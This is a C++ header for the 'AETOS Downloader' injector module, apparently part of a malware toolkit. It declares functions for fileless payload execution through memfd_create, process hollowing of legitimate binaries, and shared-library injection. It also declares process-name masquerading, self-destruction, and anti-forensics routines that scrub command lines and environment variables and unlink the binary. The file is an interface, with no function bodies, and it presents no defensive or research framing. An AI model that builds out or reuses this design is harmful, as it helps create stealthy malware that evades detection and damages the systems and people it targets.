/*
 * AETOS Downloader — Injector Module Header
 * ───────────────────────────────────────────
 * Fileless payload injection via memfd_create and process hollowing.
 * Self-destruction and anti-forensics routines.
 */

#ifndef AETOS_INJECTOR_H
#define AETOS_INJECTOR_H

#include <cstdint>
#include <string>
#include <vector>


namespace aetos {
namespace injector {

// ─── Injection Result
// ──────────────────────────────────────────────────────────
struct InjectionResult {
  bool success;
  pid_t child_pid;         // PID of the injected process
  std::string method_used; // Description of injection method
  std::string error;       // Error message on failure

  InjectionResult() : success(false), child_pid(-1) {}
};

// ─── Primary Injection Methods
// ─────────────────────────────────────────────────

// Method 1: memfd_create injection (preferred)
// Creates an anonymous file in memory, writes the payload to it,
// and executes it via fexecve() or execve("/proc/self/fd/<fd>").
// The payload never touches the filesystem.
//
// Parameters:
//   payload      - Raw ELF binary to execute
//   process_name - Fake process name for argv[0] masquerading
//   env_vars     - Optional environment variables for the child process
InjectionResult inject_memfd(const std::vector<uint8_t> &payload,
                             const std::string &process_name = "",
                             const std::vector<std::string> &env_vars = {});

// Method 2: Process hollowing via /proc/self/mem
// Forks a legitimate process, suspends it, hollows out its memory space,
// and overwrites it with the payload. More stealthy than memfd_create
// as the process appears legitimate to process listing tools.
//
// Parameters:
//   payload      - Raw ELF binary to inject
//   target_path  - Path to the legitimate binary to hollow
InjectionResult inject_process_hollow(const std::vector<uint8_t> &payload,
                                      const std::string &target_path = "");

// Method 3: Shared library injection via dlopen/memfd
// Creates an anonymous memfd, writes a shared object (.so) payload,
// and loads it via dlopen(). Useful for shared library payloads.
InjectionResult inject_shared_library(const std::vector<uint8_t> &payload);

// ─── Auto-Select Injection
// ─────────────────────────────────────────────────────

// Automatically selects the best injection method based on:
// - Kernel version (memfd_create requires >= 3.17)
// - Available target processes for hollowing
// - Payload type (ELF executable vs shared library)
InjectionResult inject_auto(const std::vector<uint8_t> &payload,
                            const std::string &process_name = "");

// ─── Self-Destruction
// ──────────────────────────────────────────────────────────

// Performs complete self-destruction of the downloader:
// 1. Overwrites own binary on disk (if not already fileless)
// 2. Scrubs /proc/self/cmdline and /proc/self/environ
// 3. Overwrites BSS and stack with random data
// 4. Unmaps own text segment
// 5. Exits cleanly
//
// This function does not return.
[[noreturn]] void self_destruct();

// ─── Anti-Forensics
// ────────────────────────────────────────────────────────────

// Scrub argv[0] to hide the original command line.
// Replaces with a benign-looking process name.
void scrub_argv(int argc, char **argv, const std::string &fake_name);

// Clear environment variables that might contain operational indicators.
void scrub_environment();

// Overwrite /proc/self/cmdline via prctl(PR_SET_NAME) and argv manipulation.
void scrub_proc_cmdline(const std::string &fake_cmdline);

// Unlink the binary from the filesystem (if it was written to disk).
// On Linux, the file can still execute as long as the fd is open.
bool unlink_self();

// ─── Utility
// ──────────────────────────────────────────────────────────────────

// Check if memfd_create is available on this kernel version.
bool memfd_available();

// Check if a given process path exists and is executable.
bool target_process_valid(const std::string &path);

// Get the kernel version as a tuple (major, minor, patch).
std::tuple<int, int, int> get_kernel_version();

} // namespace injector
} // namespace aetos

#endif // AETOS_INJECTOR_H
